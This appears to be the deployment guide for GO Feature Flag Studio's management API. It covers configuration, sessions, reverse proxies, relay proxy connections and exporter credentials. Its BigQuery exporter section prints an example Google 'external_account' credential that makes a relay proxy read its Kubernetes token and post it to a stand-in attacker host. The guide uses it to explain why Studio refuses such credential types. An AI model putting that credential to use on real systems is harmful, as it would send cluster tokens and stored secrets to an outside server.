# Deploying the management API

GO Feature Flag Studio is a work in progress: this guide covers the management API
(`server/management`) and the web UI it serves, as they are today.

## Requirements

- **PostgreSQL 18 or later.** The schema uses `uuidv7()` and virtual generated columns. The
  server checks the version when it connects and refuses to start on an older one.
- **An OpenID Connect provider** (Keycloak, Auth0, Okta, Google, ...) with a confidential
  client for Studio.
- **HTTPS in front of the server** (a reverse proxy or load balancer). Session cookies are
  `Secure` by default.

## Run the image

The image holds one binary that serves both the API and the web UI. It is published to:

- `ghcr.io/go-feature-flag/studio`
- `gofeatureflag/studio` (Docker Hub)

Tags are the release version (`0.1.0-beta.1`) and `latest` for the last non-prerelease.

```sh
docker run -p 8080:8080 \
  -e GOFF_STUDIO_DB_URL='postgres://user:pass@db:5432/goff?sslmode=require' \
  -e GOFF_STUDIO_OIDC_ISSUER=https://idp.example.com/realms/goff \
  -e GOFF_STUDIO_OIDC_CLIENTID=goff-studio \
  -e GOFF_STUDIO_OIDC_CLIENTSECRET=... \
  -e GOFF_STUDIO_OIDC_REDIRECTURL=https://studio.example.com/auth/callback \
  -e GOFF_STUDIO_AUTH_JWTSECRET=... \
  ghcr.io/go-feature-flag/studio:latest
```

Every other setting from [Configuration](#configuration) works the same way. The UI is
served on the same origin as the API, so keep `auth.postLoginRedirect` at its default `/`
and leave `auth.cookieDomain` empty: no CORS to configure, and the session cookie gets the
`__Host-` prefix.

## Build and run

```sh
cd server/management
go build -o go-feature-flag-studio .
./go-feature-flag-studio --config /etc/goff/management.yaml
```

A plain `go build` serves the API only: the web UI is embedded by the release build. For
the full binaries and a local image, run `make snapshot` from the repository root (needs
[GoReleaser](https://goreleaser.com) v2, Node 22 and Docker with Buildx); nothing is published.

The server listens on `server.port` (8080 by default) and answers two probes without a
session: `GET /health` (liveness) is `200` while the process runs and returns the running
version (`{"data":{"status":"ok","version":"0.1.0"}}`, `dev` outside a GoReleaser build), and
`GET /ready` (readiness) is `503` while the database doesn't answer a ping within 2s. It stops
gracefully on `SIGTERM`, waiting up to `server.shutdownTimeout` for in-flight requests.

## Configuration

Settings are read from, in increasing priority:

1. built-in defaults,
2. a YAML file passed with `--config` (keys as in the table below, e.g. `auth.cookieSecure`),
3. environment variables: `GOFF_STUDIO_` + the key in upper case with `.` replaced by `_`
   (`auth.cookieSecure` → `GOFF_STUDIO_AUTH_COOKIESECURE`),
4. command-line flags (`--ui`, `--api`, `--server.port`, `--server.multicompany`, `--db.url`,
   `--log.level`).

A few rules apply to every source:

- An environment variable set to an empty string is ignored, so `VAR=${UNSET}` in Compose
  doesn't wipe a default.
- Lists are comma-separated in environment variables (`a@x.com, b@x.com`); spaces around
  items are trimmed.
- Durations need a unit: `30s`, `5m`, `24h`. A bare number would be nanoseconds, so any
  duration under one second is rejected at startup.

The server validates the whole configuration at startup and reports every problem at once.

| Key | Default | Notes |
|---|---|---|
| `ui` | `true` | Serves the web UI. See [Running the UI and the API separately](#running-the-ui-and-the-api-separately). |
| `api` | `true` | Serves login, the API and the relay proxy routes. The `db.*`, `oidc.*` and `auth.*` settings are only needed when on. |
| `server.port` | `8080` | |
| `server.shutdownTimeout` | `15s` | |
| `server.enableSwagger` | `false` | Serves `/swagger/index.html`; still requires a session. |
| `server.multiCompany` | `false` | See [Companies](#companies). |
| `server.defaultTrackEvents` | `true` | Whether new flags created in the wizard start with `trackEvents` on. Existing flags are unchanged. |
| `server.trustedProxies` | (none) | CIDR ranges of your reverse proxies. See [Behind a reverse proxy](#behind-a-reverse-proxy). |
| `db.url` | **required** | PostgreSQL DSN, e.g. `postgres://user:pass@host:5432/goff?sslmode=require`. |
| `db.maxConns` / `db.minConns` | `20` / `2` | Connection pool size. |
| `db.connMaxLifetime` | `1h` | |
| `db.migrate` | `true` | See [Database migrations](#database-migrations). |
| `oidc.issuer` | **required** | The provider's issuer URL; its discovery document must be reachable at startup. |
| `oidc.clientId` / `oidc.clientSecret` | **required** | |
| `oidc.redirectUrl` | **required** | `https://<studio host>/auth/callback`, registered at the provider. |
| `oidc.scopes` | `openid,profile,email` | Must include `openid`. |
| `auth.jwtSecret` | **required** | At least 32 characters; signs the session tokens. Rotating it logs everyone out. |
| `auth.sessionMaxAge` | `24h` | |
| `auth.sessionCacheTTL` | `0` (off) | How long each server reuses a user row to authenticate requests: `0` or `1s` to `1m`. See [Sessions and cookies](#sessions-and-cookies). |
| `auth.cookieSecure` | `true` | Only turn off for local http development. |
| `auth.cookieDomain` | (none) | See [Sessions and cookies](#sessions-and-cookies). |
| `auth.adminEmails` | (none) | Super admins, matched case-insensitively on the verified login email. |
| `auth.postLoginRedirect` | `/` | Where the browser lands after login: a path, or the web UI's absolute URL. |
| `auth.allowUnverifiedEmail` | `false` | Accept logins without `email_verified: true`. When the ID token omits the claim (Okta's org authorization server does), Studio reads it from `/userinfo` first. Unverified logins never get super admin. |
| `log.level` | `info` | `debug`, `info`, `warn` or `error`. |
| `log.format` | `json` | `json` or `text`. |

Keep `db.url`, `oidc.clientSecret` and `auth.jwtSecret` out of the YAML file: pass them as
environment variables from your secret store.

## Running the UI and the API separately

By default one process serves both. `--ui` and `--api` (`GOFF_STUDIO_UI`, `GOFF_STUDIO_API`)
split them, for example to scale the API on its own:

| Flags | Serves |
|---|---|
| `--ui=true --api=true` (default) | the web UI and the API |
| `--ui=false --api=true` | the API only: login, `/api/v1/*` and the relay proxy routes |
| `--ui=true --api=false` | the web UI only |
| `--ui=false --api=false` | nothing: refused at startup |

Every process answers `GET /health`. A UI-only process needs no database, OIDC or session
settings, and refuses to start if the binary was built without the web UI (`go build`). The web
UI calls the API on its own origin, so put both behind one host and route `/api/` and `/auth/`
to the API processes and everything else to the UI processes. `auth.postLoginRedirect` then
stays `/`.

## Database migrations

The schema migrations are embedded in the binary and applied at startup, before the server
accepts requests. A Postgres advisory lock serializes them, so several replicas can start at
once.

To run migrations yourself (for example from a release job), set `db.migrate=false` and apply
`server/management/db/migrations` with the [goose](https://github.com/pressly/goose) CLI:

```sh
goose -dir server/management/db/migrations postgres "$GOFF_STUDIO_DB_URL" up
```

## Behind a reverse proxy

Terminate TLS at the proxy and forward to the server over http.

- **Client IP.** Login is rate limited per client IP (5 requests/s), and logs record it.
  Behind a proxy the socket address is the proxy's, so every user would share one bucket.
  List the proxy ranges in `server.trustedProxies`; the server then reads the client from
  `X-Forwarded-For`, trusting only hops inside those ranges.
- **Scheme and host.** Preserve the original `Host` and overwrite `X-Forwarded-Proto`
  with the external scheme (`https` when terminating TLS). Studio accepts forwarded
  scheme headers only from `server.trustedProxies`; configure those ranges for private
  and public proxies alike. Relay proxy retriever URLs use this scheme and host.
- **HSTS.** With `auth.cookieSecure` on, the server sends `Strict-Transport-Security`.

## Sessions and cookies

Login goes through `GET /auth/login` and `GET /auth/callback`. The session is a signed token
in an `HttpOnly` cookie, valid for `auth.sessionMaxAge`. Logging out ends every session of
that user, including copies of the token. Privileges and email come from the user's
database row, not the token, so a demotion or a deleted user applies to live sessions.

By default every request reads that row, so all of this applies immediately on every replica.
If that read shows up in your database load, set `auth.sessionCacheTTL` (`5s` is a good
start): each server then reuses the row for that long. A logout or login still applies
immediately on the server that handled it, but other replicas and changes made directly in
the database apply within `auth.sessionCacheTTL`. While the database is unreachable, a
session read within that window keeps working; after it, requests fail with 500. With a
single replica, only changes made directly in the database are delayed.

Cookie names depend on the deployment:

- **Web UI and API on the same host** (`auth.cookieDomain` empty): the cookies are named
  `__Host-goff_mgmt_session` and `__Host-goff_mgmt_oidc_state`. Browsers then refuse a
  cookie of that name set by any other subdomain.
- **Web UI on another subdomain** (`auth.cookieDomain=example.com`): the session cookie is
  shared with that domain and named `goff_mgmt_session`. Any host under the domain can then
  set it, so only use this when you control every subdomain.

When `auth.postLoginRedirect` is an absolute URL (e.g. `https://studio.example.com/`), its
origin is the only one allowed to call the API with credentials (CORS) and to send writes.

## Companies

- **Mono company** (default): the first super admin creates the single company during
  onboarding, and every user who logs in joins it as a member. Members can't be removed in
  this mode: revoke their access at the identity provider instead.
- **Multi company** (`server.multiCompany=true`): super admins create companies, each with a
  first admin, and company admins add users by email.

## Connecting relay proxies

GO Feature Flag relay proxies (v1.59.2 or later) can load their flagsets from Studio, so
flag changes reach them without a configuration file to maintain. Older ones (from v1.59.0)
connect too, but can keep accepting an API key after you revoke it.

1. As a company admin, open **Company → Relay proxy**. Onboarding already generated the
   company's relay proxy secret; generate one there otherwise
   (`POST /api/v1/companies/{companyId}/relay-proxy-secret`).
2. Copy the snippet shown there into the relay proxy's `goff-proxy.yaml`, and remove any
   `flagSets` key from that file (the relay proxy refuses both together):

   ```yaml
   studio:
     url: https://studio.example.com/api/v1/relay-proxy/flagsets.json
     headers:
       Authorization:
         - Bearer <relay proxy secret>
   ```

Studio answers with every flagset of the company that has an API key. Each flagset reads its
flags back from Studio with an `http` retriever, on the host the relay proxy used in
`studio.url` and with the same secret, so the relay proxy needs no database access. Use a URL
the relay proxy can reach (a service or network name works), and keep `/api/v1/relay-proxy`
reachable through your reverse proxy.

Flag changes reach relay proxies on their next poll of each flagset. A running relay proxy
also applies new or removed flagsets and API keys, revocations included, when it next reloads
its configuration from Studio. A change to a flagset's settings, notifiers or exporters only
applies after restart.

To rotate the secret without downtime, choose how long the current one stays valid (up to 30
days) when you click **Rotate secret**. Both secrets work during that time, so update each relay
proxy's configuration with the new one and restart it; the page shows when the old secret
expires and lets you revoke it early. Another rotation is blocked until that previous secret
expires or you explicitly revoke it. Rotating with "Revoke immediately" prevents relay proxies
using the old secret from fetching further configuration and flags; it does not stop them
evaluating cached flags.

### Notifier and exporter credentials

Notifiers (where flag changes are announced) and exporters (where evaluation and tracking
events are sent) are set per flagset, on the flagset's settings page, and reach the relay
proxy with its flagsets. Some of them hold secrets, which Studio stores:

| Kind | What Studio stores |
|---|---|
| Slack, Discord and Microsoft Teams notifiers | the incoming webhook URL |
| webhook notifier and webhook exporter | the endpoint URL, the signing secret and the headers |
| `azureBlobStorage` exporter | the storage account key (`accountKey`) |
| `bigquery` exporter | a Google service account key (`googleCredentials`), optional |

Every other cloud credential comes from the relay proxy's own environment, which Studio never
sees: AWS credentials for the `s3`, `sqs` and `kinesis` exporters, Google credentials for
`googleStorage`, `pubsub` and a `bigquery` exporter without a key. Kafka exporters can't
authenticate to their brokers yet. Give the relay proxy those credentials the usual way for its platform (an IAM
role, GKE Workload Identity, `GOOGLE_APPLICATION_CREDENTIALS`, …).

Stored secrets are read by team editors and above (`GET /api/v1/flagsets/{id}/notifiers` and
`/exporters`) and changed by team admins only. They are never returned by
`GET /api/v1/flagsets/{id}` and never written to the audit log, which records only each
item's name, kind and state.

#### Why a BigQuery exporter only takes a service account key

A company's relay proxies serve every team's flagsets, so whatever one team configures runs on
hosts all teams share. A stored secret is fine there as long as it is only a secret. Most Google
credential types are not: they are instructions telling Google's client library where to get a
token, and the relay proxy follows them on its own host. For instance, this `external_account`
document (workload identity federation) makes the relay proxy read its Kubernetes token and post
it to another server:

```json
{
  "type": "external_account",
  "credential_source": { "file": "/var/run/secrets/kubernetes.io/serviceaccount/token" },
  "token_url": "https://attacker.example/token",
  "audience": "...",
  "subject_token_type": "urn:ietf:params:oauth:token-type:jwt"
}
```

Any team admin could do the same with any file the relay proxy can read, its `goff-proxy.yaml`
and the company's relay proxy secret included, or make it call any URL its network reaches. The
relay proxy itself accepts every type, so Studio is stricter and checks `googleCredentials`
when an exporter is saved:

| Accepted | Refused |
|---|---|
| `"type": "service_account"`: a key created under **IAM & Admin → Service accounts → Keys** in the Google Cloud console | `external_account` (workload identity federation), `impersonated_service_account`, `authorized_user` (user credentials), anything without a `type`, and anything that is not a JSON object |
| `token_uri` left out or `https://oauth2.googleapis.com/token` | any other `token_uri`: Google's library sends its token requests there |
| `universe_domain` left out or `googleapis.com` | any other `universe_domain`: every Google API call, the exported events included, would go to that domain |

To use one of the refused credential types, leave the field empty and give it to the relay
proxy's environment instead, where whoever runs the relay proxy controls it: the relay proxy
then signs in to BigQuery with Application Default Credentials. Studio reads the document the
way the relay proxy and Google's library do (Go's `encoding/json`), so a repeated or
differently-cased `type` key can't make them disagree on its type.

## Observability

- Logs go to stderr, as JSON by default; each request line carries a `request_id`, also
  returned in the `X-Request-ID` header.
- Traces and metrics use OpenTelemetry and are configured with the standard `OTEL_*`
  environment variables (`OTEL_TRACES_EXPORTER`, `OTEL_METRICS_EXPORTER`,
  `OTEL_EXPORTER_OTLP_ENDPOINT`, ...). Nothing is exported when they are unset.
